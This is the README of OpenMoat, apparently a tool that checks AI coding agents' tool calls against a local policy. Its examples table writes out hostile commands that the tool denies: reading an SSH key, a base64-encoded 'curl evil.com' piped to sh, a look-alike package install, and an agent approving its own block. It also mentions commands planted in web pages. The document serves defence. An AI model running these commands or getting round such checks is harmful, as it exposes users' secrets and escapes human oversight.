<h1 align="center">OpenMoat</h1>

<p align="center">
  <b>OpenMoat checks each tool call your AI coding agents make, before it runs, against one policy on your machine.</b><br>
  It denies reads of your secrets and sends to hosts you did not list, holds what outlives
  the session for your review, and records every decision. Fourteen agents, macOS, Linux and Windows.
</p>

<p align="center">
  <a href="https://github.com/crocodile-labs/openmoat/actions/workflows/ci.yml"><img src="https://img.shields.io/github/actions/workflow/status/crocodile-labs/openmoat/ci.yml?branch=main&style=flat-square&label=ci" alt="CI status"></a>
  <a href="https://github.com/crocodile-labs/openmoat/releases"><img src="https://img.shields.io/github/v/release/crocodile-labs/openmoat?style=flat-square&label=release" alt="Latest release"></a>
  <a href="https://crates.io/crates/openmoat"><img src="https://img.shields.io/crates/v/openmoat?style=flat-square&label=crates.io" alt="crates.io"></a>
  <a href="#license"><img src="https://img.shields.io/badge/license-Apache--2.0%20OR%20MIT-blue?style=flat-square" alt="License: Apache-2.0 or MIT"></a>
  <a href="https://github.com/crocodile-labs/openmoat/stargazers"><img src="https://img.shields.io/github/stars/crocodile-labs/openmoat?style=flat-square&logo=github" alt="GitHub stars"></a>
</p>

<p align="center">
  <a href="#what-protects-what">What protects what</a> · <a href="#install">Install</a> · <a href="#the-first-two-minutes">First two minutes</a> · <a href="#features">Features</a> · <a href="#agents">Agents</a> · <a href="#limits">Limits</a> · <a href="docs/README.md">Docs</a> · <a href="https://openmoat.dev">Website</a> · <a href="https://x.com/openmoat">X (Twitter)</a>
</p>

<!-- demo video (52 s): normal work allowed; a look-alike package held for review; an SSH key sent off the machine denied; a command planted in a web page held for review; openmoat watch and openmoat why. Real openmoat output (docs/DEMO.md). -->
https://github.com/user-attachments/assets/017fbe34-b743-477f-b4a1-faa5216ee956

## What OpenMoat does

An AI coding agent such as Claude Code or Codex works through **tool calls**: it runs a
shell command, reads or writes a file, fetches a page or calls an MCP server. Most
agents let a program check each call first, through a **hook**. OpenMoat is that
program:

1. **Before a call runs,** the agent's hook sends it to OpenMoat.
2. **OpenMoat reads what the call really does:** it expands variables, decodes base64,
   reads PowerShell, and finds every file, host and program the call touches.
3. **It answers from one policy file,** `~/.moat/policy.yaml`. When one call does several
   things, the strictest answer wins, and an allow rule never overrides a deny rule:

   | Verdict | For | What happens |
   |---|---|---|
   | **allow** | normal development work | the call runs |
   | **defer** | anything the policy has no rule for | the agent's own prompt decides, as it would without OpenMoat |
   | **review** | effects that outlive the session: a git hook, a CI file, a login item | the call waits for you |
   | **deny** | what must never happen: secrets read or sent, OpenMoat switched off | the call never runs, and the agent is told why |

4. **It records the decision** in a local audit log, with secrets masked.

Where an OS sandbox applies (an agent's own, or `openmoat run`), the operating system
also confines what an allowed call runs. Rules decide, not an AI model. OpenMoat sends
nothing off your machine unless you set that up (phone approvals or live audit
delivery). How it works: [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md).

## What protects what

OpenMoat's policy check runs on every call an agent's hook reports. Whether the
operating system also stands behind it depends on how the call runs.

**Hook only: the policy check is the only thing between an allowed call and your
machine.** Once OpenMoat answers allow, the call runs with your permissions, so a call
the check misreads gets through. This is the case for:

- Claude Code's and Cursor's file tools, `WebFetch`, and MCP servers that `openmoat mcp
  wrap` does not start in a sandbox, on every OS: the agents' own sandboxes confine only
  the commands they run.
- Every call of OpenClaw, GitHub Copilot CLI, pi, Gemini CLI, OpenCode, Hermes Agent,
  the Cline CLI, goose, the Antigravity CLI, Qwen Code and Crush: none of them has a
  sandbox OpenMoat sets up.
- Every call of Claude Code and Cursor on native Windows, where their sandboxes do not
  run.

**Under an agent's own sandbox, or `openmoat run`: the OS also refuses what the sandbox
covers,** such as a secret read, a write outside the project or a connection to a host
the policy does not list, even when the check got a call wrong.

- `openmoat init` writes the agents' own sandboxes from the policy: Claude Code's
  (macOS, Linux, WSL2; it covers `Bash`, `PowerShell` and `Monitor`), Codex's (the
  commands it runs; a preview on Windows) and Cursor's (macOS, Linux; a preview, and
  some commands Cursor runs outside it).
- `openmoat run -- <agent>` puts the whole agent in one sandbox, its file tools, fetches
  and MCP servers included. `openmoat status` names the command for each agent, or says
  why there is none (the Antigravity CLI, the Cline CLI and OpenCode have none yet). On
  Windows it is a preview: see [Install](#install).

Each agent on each OS: [docs/PROTECTION.md](docs/PROTECTION.md). What none of these
stops: [docs/LIMITS.md](docs/LIMITS.md).

## Install

Run one line in your own terminal (not inside an agent):

```bash
# macOS and Linux
curl --proto '=https' --tlsv1.2 -LsSf https://raw.githubusercontent.com/crocodile-labs/openmoat/main/scripts/install.sh | sh

# Homebrew (macOS, Linux)
brew install crocodile-labs/tap/openmoat && openmoat init
```

```powershell
# Windows (PowerShell)
irm https://raw.githubusercontent.com/crocodile-labs/openmoat/main/scripts/install.ps1 | iex
```

> [!WARNING]
> **Windows is a preview.** The hooks apply the policy, but:
> - **No real agent has been tested on Windows yet** (#135). The tests there run
>   OpenMoat with recorded agent payloads and `cmd.exe`, not a real Claude Code or Codex.
> - **Claude Code and Cursor get no OS sandbox** on native Windows, so every call of
>   theirs is hook only. For OS confinement, run the agent and `openmoat` inside WSL2.
> - **`openmoat run` holds writes and processes only**, until you run `openmoat
>   agent-account setup`, which holds reads in your profile and the network too. Even
>   then **name lookups leave the machine** through Windows' DNS Client service, so a
>   run scores 95/100 and `sandbox.strict: true` refuses it.
>
> Details: [docs/INSTALL.md](docs/INSTALL.md#windows-preview) ·
> [docs/SANDBOX.md](docs/SANDBOX.md#openmoat-run-on-windows-preview).

The install scripts check the download's SHA-256 and, when the GitHub CLI (`gh`) is
installed and signed in, its build attestation from OpenMoat's release workflow (without
`gh` they say that only the checksum was checked; `sh -s -- --require-attestation` makes
that stop the install). Then they put `openmoat` in `~/.cargo/bin` and ask before each
change: adding that folder to your PATH, and running `openmoat init`. Say no and nothing
else changes. What each install path verifies:
[docs/INSTALL.md](docs/INSTALL.md#what-each-install-path-verifies). `cargo install openmoat --locked`, the
release's own installers and a build from source: [docs/INSTALL.md](docs/INSTALL.md#install).

**Undo:** `openmoat uninstall` puts back every file `init` changed.

## The first two minutes

**1. Set up: `openmoat init`.** It writes the default policy, then shows one line per
agent it finds and asks `Protect? [Y/n/d]` (`d` shows the full diff). Every file is
backed up before it changes, and an agent already set up is not asked again:

```
OpenMoat 0.32.0-dc2 · protecting the agents on this machine

  Each file is backed up first · d shows the full diff · openmoat uninstall undoes it

  Claude Code         ~/.claude    already set up  ✔
  …

✔ 5 agents protected
  …
Backups saved · undo everything: openmoat uninstall · check any time: openmoat status · details: openmoat init --verbose
```

Then start a new agent session, so it reads the new settings. Codex runs a new hook
only after you trust it in its `/hooks` screen; `init` lists such steps at the end.

**2. See a call blocked**, without running anything: `openmoat policy check "cat
~/.ssh/id_rsa"` decides one call, and `openmoat demo` shows a short list of examples.
When an agent's call is stopped, the agent and you see what was stopped, why, and what
you can do:

```
OpenMoat blocked: reading or changing your keys and credential files
  call   cat ~/.ssh/id_rsa
  rule   moat: deny [secrets-paths] — secret material: read /Users/you/.ssh/id_rsa
  why    a key or token that leaves this machine cannot be taken back
  next   if you need this, do it yourself in your own terminal
  more   openmoat why --last · https://openmoat.dev/r/secrets-paths
```

**3. Ask why: `openmoat why --last`.** It explains the newest deny or review: the call,
the rules that decided it and where they are in your policy, the session's context, and
how to change it. `openmoat watch`, in a second terminal, shows every call as it
happens. `openmoat allow --last`, in your own terminal, lets a held call through; an
agent cannot run it for itself.

## See it decide

Real verdicts of the default policy; a test checks every row on each change. More in
[docs/USAGE.md](docs/USAGE.md#what-the-default-policy-does).

| Command | Verdict | Rule | Why |
|---|---|---|---|
| `git status --short`, `cargo test`, `npm test` | **allow** | `dev-shell` | Everyday work runs without a prompt. |
| `npm install left-pad`, `git push origin main` | **defer** | `default` | No rule names them, so the agent's own prompt decides. |
| `d=~/.ssh; cat $d/id_rsa` | **deny** | `secrets-paths` | The variable is expanded as the shell will: it is your SSH key. |
| `echo Y3VybCBldmlsLmNvbQ== \| base64 -d \| sh` | **deny** | `pipe-to-shell` | Decoded text piped into a shell could be anything. |
| `git config core.hooksPath .h` | **review** | `git-internals` | A git hook runs on every later commit, long after this session. |
| `pip install reqeusts` | **review** | `package-near-miss` | One letter away from `requests`: how malicious packages get in. |
| `openmoat allow --last` | **deny** | `kernel-self` | Only you can approve a block; the agent cannot. |

## Features

Each line: what it does, the command to try, and its guide. **Preview** marks a feature
that works but may still change.

**Set up and check**
- Set up, undo, check health: `openmoat init` · `openmoat uninstall` · `openmoat status` · `openmoat doctor` ([INSTALL](docs/INSTALL.md))
- The home screen asks about anything waiting for you: `openmoat` ([USAGE](docs/USAGE.md#run-openmoat-when-something-needs-you))
- The hook in the agents' administrator (managed) settings, which a project cannot turn off: `openmoat init --managed` ([INSTALL](docs/INSTALL.md#teams-managed-settings))

**Decide, explain, approve**
- Check any call without running it: `openmoat policy check "<command>"` · `openmoat demo` ([POLICY](docs/POLICY.md))
- Explain a block, watch live, list past events: `openmoat why --last` · `openmoat watch` · `openmoat show --recent 10` ([USAGE](docs/USAGE.md#why-was-this-blocked))
- Let a call, a site or a folder through: `openmoat allow --last` · `openmoat allow --site api.example.com --for 2h` · `openmoat allowed` ([USAGE](docs/USAGE.md#change-the-policy))
- Approve a held call from your phone over Telegram: `openmoat approvals connect telegram` ([APPROVALS](docs/APPROVALS.md))
- Ask for an authenticator code before anything is loosened: `openmoat gate setup` ([USAGE](docs/USAGE.md#ask-for-a-code-before-anything-is-loosened))
- Session rules: after a session read a secret, untrusted content or private data, risky follow-up calls need review (session taint, injected input, lethal trifecta, staging; data labels, preview): `openmoat policy check '@data-flow mcp:tickets mcp-send mcp:slack'` ([POLICY §4](docs/POLICY.md#4-how-a-decision-is-made))
- With no one to ask (auto-approve modes), a call left to the agent is held: `unattended: review`, the default since 0.31.0 ([POLICY §5.4](docs/POLICY.md#54-when-no-one-is-asked-unattended))
- Lockfiles checked before an install reads them: look-alike names, install scripts, changed hashes ([POLICY §4.2.1](docs/POLICY.md#421-the-lockfile-check-at-install))

**Change and share the policy**
- Edit, lint, compare, upgrade: `openmoat policy edit` · `openmoat policy lint` · `openmoat policy diff OLD NEW --widen` · `openmoat policy upgrade --dry-run` ([POLICY](docs/POLICY.md))
- Repository rules for everyone who clones: commit `.moat/policy.yaml`; `openmoat trust` lets it allow too ([POLICY §10](docs/POLICY.md#10-repository-policy))
- Signed policy packs and team bundles that can only narrow: `openmoat policy install` · `openmoat team join <bundle> --signer "<key>"` · `openmoat inventory` ([TEAM](docs/TEAM.md))
- Other hooks and git programs the agents load, listed and accepted (a new one holds the agent's calls until you accept it): `openmoat hooks list` · `openmoat hooks accept` ([USAGE](docs/USAGE.md#other-hooks-the-agents-run))

**Confine with the OS**
- Run any agent in one sandbox made from the policy, network only through OpenMoat's proxy: `openmoat run -- <agent>` (macOS 13+, Linux; Windows preview) ([SANDBOX](docs/SANDBOX.md))
- Start a hook-only agent confined whenever you type its name: `openmoat confine <agent>` ([SANDBOX](docs/SANDBOX.md#agents-openmoat-writes-no-sandbox-for))
- Score the boundary out of 100, pass only an allowlist of your environment: `openmoat run --print-boundary -- <agent>` · `openmoat run --scrub-env -- <agent>` ([SANDBOX](docs/SANDBOX.md#the-protection-score-and-strict-mode))
- Put the project's files back from a snapshot (`openmoat run` takes one before and after): `openmoat restore` ([USAGE](docs/USAGE.md#put-the-projects-files-back))
- Windows: the agent as its own account, preview: `openmoat agent-account setup` ([USAGE](docs/USAGE.md#run-the-agent-as-its-own-windows-account))
- macOS: the agent in a Linux virtual machine, preview: `openmoat run --vm -- <agent>` ([SANDBOX](docs/SANDBOX.md#the-vm-boundary))

**Network, tokens and MCP servers**
- A default-deny egress proxy, also as a user service on macOS and Linux: `openmoat proxy install` ([POLICY §5.2](docs/POLICY.md#52-openmoat-proxy))
- Keep a token from the agent; the proxy adds it for one host: `openmoat secret add gh` ([USAGE](docs/USAGE.md#keep-a-token-from-the-agent))
- Pin MCP servers and run them through OpenMoat's gateway: `openmoat mcp accept` · `openmoat mcp wrap <server>` ([USAGE](docs/USAGE.md#mcp-servers-through-the-gateway))
- Remote MCP servers, sign-in kept from the agent, preview: `openmoat mcp login <server> --url <url>` ([USAGE](docs/USAGE.md#remote-mcp-servers))

**Audit and evidence**
- Timelines and summaries, also in a browser: `openmoat replay --since today` · `openmoat report --since 7d` · `openmoat serve` ([USAGE](docs/USAGE.md#review-what-the-agent-did))
- Which commit lines agent sessions wrote: `openmoat provenance --range HEAD~5..HEAD` ([PROVENANCE](docs/PROVENANCE.md))
- Export, verify and sign the hash-chained log: `openmoat audit export` · `openmoat audit checkpoint`; a witness cosigns: `--witness <url>` ([USAGE](docs/USAGE.md#check-that-the-audit-log-was-not-changed))
- Live delivery to a SIEM, control evidence, time cost: `openmoat audit deliver test` · `openmoat audit evidence --since 30d` · `openmoat audit stats` ([DELIVERY](docs/DELIVERY.md) · [COMPLIANCE](docs/COMPLIANCE.md) · [DISTURBANCE](docs/DISTURBANCE.md))

**CI, tests and your own product**
- Check a pull request, locally or as a GitHub Action: `openmoat policy check-diff --base origin/main` ([MERGE_CHECK](docs/MERGE_CHECK.md))
- The bundled scenarios as every agent's hook payloads: `openmoat bench`; your own calls: `openmoat bench --calls <file> --host <agent>` ([MOATBENCH](docs/MOATBENCH.md))
- The same decisions inside your own agent: `npm install @openmoat/sdk` · `cargo add openmoat-sdk` ([SDK](docs/SDK.md))

Every feature by agent and OS: [docs/FEATURES.md](docs/FEATURES.md). Every command:
[docs/USAGE.md](docs/USAGE.md#commands).

## Agents

`openmoat init` finds the agents installed and asks before it sets up each:

<!-- generated:hosts-agents -->
| Agent | Protection | Set up only this agent | Per OS |
|---|---|---|---|
| Claude Code | hook + OS sandbox (macOS, Linux, WSL2); hook only on native Windows | `openmoat init --hosts claude-code` | [details](docs/PROTECTION.md#claude-code) |
| Codex | hook + OS sandbox | `openmoat init --hosts codex` | [details](docs/PROTECTION.md#codex) |
| Cursor | hook + OS sandbox (macOS, Linux); hook only on Windows | `openmoat init --hosts cursor` | [details](docs/PROTECTION.md#cursor) |
| OpenClaw | hook only | `openmoat init --hosts openclaw` | [details](docs/PROTECTION.md#openclaw) |
| GitHub Copilot CLI | hook only | `openmoat init --hosts copilot-cli` | [details](docs/PROTECTION.md#github-copilot-cli) |
| pi | hook only | `openmoat init --hosts pi` | [details](docs/PROTECTION.md#pi) |
| Gemini CLI | hook only | `openmoat init --hosts gemini-cli` | [details](docs/PROTECTION.md#gemini-cli) |
| OpenCode | hook only | `openmoat init --hosts opencode` | [details](docs/PROTECTION.md#opencode) |
| Hermes Agent | hook only | `openmoat init --hosts hermes` | [details](docs/PROTECTION.md#hermes-agent) |
| Cline CLI | hook only | `openmoat init --hosts cline` | [details](docs/PROTECTION.md#cline-cli) |
| goose | hook only | `openmoat init --hosts goose` | [details](docs/PROTECTION.md#goose) |
| Antigravity CLI | hook only | `openmoat init --hosts antigravity-cli` | [details](docs/PROTECTION.md#antigravity-cli) |
| Qwen Code | hook only | `openmoat init --hosts qwen-code` | [details](docs/PROTECTION.md#qwen-code) |
| Crush | hook only | `openmoat init --hosts crush` | [details](docs/PROTECTION.md#crush) |
| Continue CLI | not checked yet; use `openmoat run` | none | [details](docs/PROTECTION.md#continue-cli) |
<!-- /generated -->

**hook + OS sandbox:** the hook checks each call, and the agent's own sandbox, written
from the same policy, confines the commands it runs. **hook only:** the hook's decision
is the only check, unless you start the agent with `openmoat run` (`openmoat status`
names the command for each). The real goose and GitHub Copilot CLI (Linux, macOS) and
Gemini CLI (Linux) passed OpenMoat's weekly run under `openmoat run`, so from the next
release `init`'s question whether to start them that way defaults to yes there. Editors: [docs/IDE.md](docs/IDE.md). Another agent:
[docs/ADDING_AN_AGENT.md](docs/ADDING_AN_AGENT.md).

## Limits

OpenMoat checks the tool calls an agent's hook reports. It does not confine every call:

- **A deferred call runs if your agent lets it.** In auto-approve modes only `deny` and
  `review` stop a call.
- **Without an OS sandbox, the hook decides alone.** For hook-only agents an allowed call
  runs with your permissions.
- **Allowed code is not inspected.** An allowed `npm test` runs whatever it contains; only
  a sandbox bounds it.
- **Some agents run a call when the hook fails** or is not loaded, and agent settings can
  turn hooks off. `openmoat status` reports what it can see. A hook that crashes or
  cannot start lets the call run unchecked in Claude Code before 2.1.295 (from 2.1.295
  `openmoat init` writes `onFailure: "block"`), in the Cline CLI when OpenMoat's hook
  script cannot start (native Windows), and in the Continue CLI, which runs no hooks.
  To close that, update the agent and run `openmoat init` again, or start it with
  `openmoat run`, whose OS sandbox holds when the hook does not. With
  `sandbox.strict: true` in your policy OpenMoat denies every call of such an agent
  outside `openmoat run` (`openmoat doctor` names each one and its fix).
- **A program running as you outside any sandbox** can change the policy and the lock.

The full list: [docs/LIMITS.md](docs/LIMITS.md). Per agent:
[docs/THREAT_MODEL.md](docs/THREAT_MODEL.md#5-known-limitations).

## Proof

`openmoat bench` sends OpenMoat's own attack and everyday scenarios as each agent's hook
payloads. On 0.31.0, as on 0.30.0, none of the 762 attack runs was allowed, and none of
the 844 everyday steps was denied (26 were held for review, as the scenarios expect). OpenMoat's
authors wrote these scenarios, so they show that the policy and the benchmark agree, not
that OpenMoat is complete ([docs/MOATBENCH.md](docs/MOATBENCH.md)). Results on attack sets others wrote:
[docs/BENCHMARKS.md](docs/BENCHMARKS.md). Every security claim is a test in
[tests/conformance/](tests/conformance/). Found a way past it? [Break OpenMoat](docs/CHALLENGE.md).

## Status

**Usable daily.** The latest release is `0.32.0-dc2`. The policy format and the commands can
still change before 1.0; every such change has a CHANGELOG line. To upgrade, update the
binary the way you installed it, then run `openmoat doctor` and `openmoat policy upgrade`
in your own terminal ([what 0.32.0-dc2 changes](docs/INSTALL.md#from-0320-dc1-to-0320-dc2)). What
comes next: [docs/ROADMAP.md](docs/ROADMAP.md). Releases up to 0.7.0 called the command
`moat`; that name still runs `openmoat` for a few releases.

## Contributing

A false positive, a rule, another agent, a way past OpenMoat: start with
[CONTRIBUTING.md](CONTRIBUTING.md) and [AGENTS.md](AGENTS.md), then pick a
[`good first issue`](https://github.com/crocodile-labs/openmoat/labels/good%20first%20issue).
AI-assisted pull requests are welcome; a maintainer reviews each
([GOVERNANCE.md](GOVERNANCE.md), [code of conduct](CODE_OF_CONDUCT.md)). Questions:
[r/openmoat](https://www.reddit.com/r/openmoat/), [issues](https://github.com/crocodile-labs/openmoat/issues/new/choose).

## Security

Found a way past OpenMoat, or another vulnerability? Report it privately as described in
[SECURITY.md](SECURITY.md), not in a public issue. A valid bypass becomes a conformance
fixture before the fix is published.

## License

Licensed under either of [Apache License 2.0](LICENSE-APACHE) or [MIT license](LICENSE),
at your option.

Unless you explicitly state otherwise, any contribution intentionally submitted for
inclusion in OpenMoat by you, as defined in the Apache-2.0 license, shall be dual
licensed as above, without any additional terms or conditions.
